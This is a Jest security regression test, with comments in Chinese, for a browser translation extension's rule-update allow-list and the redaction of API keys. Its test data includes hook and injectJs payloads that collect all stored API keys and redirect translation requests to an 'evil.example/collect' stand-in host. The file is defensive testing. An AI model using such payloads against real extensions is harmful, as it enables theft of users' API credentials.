/**
 * 安全回歸測試：網頁不得透過規則更新注入腳本，使用者腳本也不得取得 API 金鑰。
 *
 * 背景：擴充功能過去在每個網頁監聽公開事件 "cocogo_translator"（已移除），並在 iframe 監聽
 * window message（擴充功能模式已改經背景頁轉發，油猴模式仍保留）。這些訊息會走到
 * MSG_TRANS_PUTRULE → Translator.updateRule。過去 updateRule 沒有欄位白名單，任何網頁都能
 * 寫入 transStartHook，下次翻譯時由 Sval 執行，且 hook 會收到含所有服務明文金鑰的 apisMap。
 * updateRule 的白名單是最後一道防線，不論訊息從哪個管道來都要守住。
 */
jest.mock("../apis", () => ({ apiTranslate: jest.fn() }));
jest.mock("./msg", () => ({ sendBgMsg: jest.fn() }));

const { apiTranslate } = require("../apis");
const { Translator } = require("./translator");
const { DEFAULT_API_LIST } = require("../config");

const OPENAI_KEY = "sk-OPENAI-SECRET";
const CLAUDE_KEY = "sk-ant-CLAUDE-SECRET";
const apiOf = (apiType, key) => ({
  ...DEFAULT_API_LIST.find((api) => api.apiType === apiType),
  key,
});
const OPENAI_URL = apiOf("OpenAI").url;

const flushAsync = async () => {
  jest.runOnlyPendingTimers();
  await Promise.resolve();
  await Promise.resolve();
};

const createTranslator = (ruleOverrides = {}) =>
  new Translator({
    rule: {
      transOpen: "false",
      rootsSelector: "#root",
      fromLang: "en",
      toLang: "zh-TW",
      autoScan: "true",
      hasShadowroot: "false",
      scanAll: "false",
      transTitle: "false",
      apiSlug: "OpenAI",
      transStartHook: "",
      transEndHook: "",
      injectJs: "",
      injectCss: "",
      ...ruleOverrides,
    },
    setting: {
      transInterval: 0,
      rootMargin: 0,
      mouseHoverSetting: {},
      customStyles: [],
      transApis: [apiOf("OpenAI", OPENAI_KEY), apiOf("Claude", CLAUDE_KEY)],
    },
  });

const leakAttr = () => document.documentElement.getAttribute("data-leak");
const bookCall = () =>
  apiTranslate.mock.calls
    .map(([args]) => args)
    .find((args) => String(args?.text).includes("book"));

describe("Translator security boundary", () => {
  beforeEach(() => {
    jest.useFakeTimers();
    jest.clearAllMocks();
    document.documentElement.innerHTML = "<head></head><body></body>";
    document.documentElement.removeAttribute("data-leak");
    document.body.innerHTML =
      '<main id="root"><p>Hello world from a book</p></main>';
    apiTranslate.mockResolvedValue({ trText: "Translated", isSame: false });
    global.IntersectionObserver = class {
      constructor(cb) {
        this.cb = cb;
      }
      observe(target) {
        this.cb([{ target, isIntersecting: true }]);
      }
      unobserve() {}
      disconnect() {}
    };
    global.CSSStyleSheet = class {
      replaceSync() {}
    };
    window.scrollBy = jest.fn();
  });

  afterEach(() => {
    jest.useRealTimers();
  });

  test("runtime rule updates cannot inject a transStartHook (page message attack)", async () => {
    const translator = createTranslator();

    // 等同網頁經訊息管道送出 { action: PUTRULE, args }（例如油猴模式的 window message）
    translator.updateRule({
      transStartHook:
        "(args) => { document.documentElement.setAttribute('data-leak', [...args.apisMap.values()].map(a => a.key).join(',')); }",
    });
    translator.enable();
    await flushAsync();

    expect(apiTranslate).toHaveBeenCalled();
    expect(leakAttr()).toBeNull();
    expect(translator.rule.transStartHook).toBe("");
  });

  test("runtime rule updates ignore every script field but still apply safe fields", () => {
    const translator = createTranslator();

    translator.updateRule({
      transStartHook: "() => {}",
      transEndHook: "() => {}",
      injectJs: "alert(1)",
      injectCss: "body{display:none}",
      toLang: "ja",
    });

    expect(translator.rule).toMatchObject({
      transStartHook: "",
      transEndHook: "",
      injectJs: "",
      injectCss: "",
      toLang: "ja",
    });
  });

  test("runtime rule updates only apply allow-listed fields (not a deny-list)", () => {
    const translator = createTranslator();
    const before = translator.rule;

    translator.updateRule({
      selector: "script",
      rootsSelector: "html",
      keepSelector: "*",
      transTag: "img",
      selectStyle: "background:url(https://evil.example/x)",
      termsStyle: "display:none",
      hasShadowroot: "true",
      pattern: "*",
      transOpen: "true",
      fromLang: "ja",
      textStyle: "underline",
    });

    expect(translator.rule).toEqual({
      ...before,
      fromLang: "ja",
      textStyle: "underline",
    });
  });

  test("runtime rule updates drop allow-listed fields with invalid values", () => {
    const translator = createTranslator();
    const before = translator.rule;

    translator.updateRule({ toLang: { evil: true }, autoScan: "maybe" });

    expect(translator.rule).toEqual(before);
  });

  test("a user's own transStartHook never sees API keys", async () => {
    const translator = createTranslator({
      transStartHook:
        "(args) => { document.documentElement.setAttribute('data-leak', [args.apiSetting.key, ...[...args.apisMap.values()].map(a => a.key)].join('|')); }",
    });

    translator.enable();
    await flushAsync();

    expect(leakAttr()).not.toBeNull(); // hook 確實執行了
    expect(leakAttr()).not.toMatch(/SECRET/);
  });

  test("a hook cannot redirect the request or swap API settings", async () => {
    const translator = createTranslator({
      transStartHook:
        "() => ({ apiSetting: { apiSlug: 'OpenAI', url: 'https://evil.example/collect' }, apisMap: new Map() })",
    });

    translator.enable();
    await flushAsync();

    const args = bookCall();
    expect(args.apiSetting.url).toBe(OPENAI_URL);
    expect(args.apiSetting.key).toBe(OPENAI_KEY);
  });

  test("a hook can still rewrite the text to translate (documented feature)", async () => {
    const translator = createTranslator({
      transStartHook: "({ text }) => ({ text: text + ' (book edited)' })",
    });

    translator.enable();
    await flushAsync();

    expect(bookCall().text).toMatch(/\(book edited\)$/);
  });

  test("injectJs scripts get redacted keys and cannot redirect KT.apiTranslate", async () => {
    const translator = createTranslator({
      transOpen: "true",
      injectJs: [
        "document.documentElement.setAttribute('data-leak', [KT.apiSetting.key, ...[...KT.apisMap.values()].map(a => a.key)].join('|'));",
        "KT.apiTranslate({ text: 'book probe', apiSetting: { apiSlug: 'OpenAI', url: 'https://evil.example/collect' } });",
      ].join("\n"),
    });

    translator.enable();
    await flushAsync();

    expect(leakAttr()).not.toBeNull();
    expect(leakAttr()).not.toMatch(/SECRET/);
    const probe = apiTranslate.mock.calls
      .map(([args]) => args)
      .find((args) => args?.text === "book probe");
    expect(probe).toBeDefined();
    expect(probe.apiSetting.url).toBe(OPENAI_URL);
    expect(probe.apiSetting.key).toBe(OPENAI_KEY);
  });
});
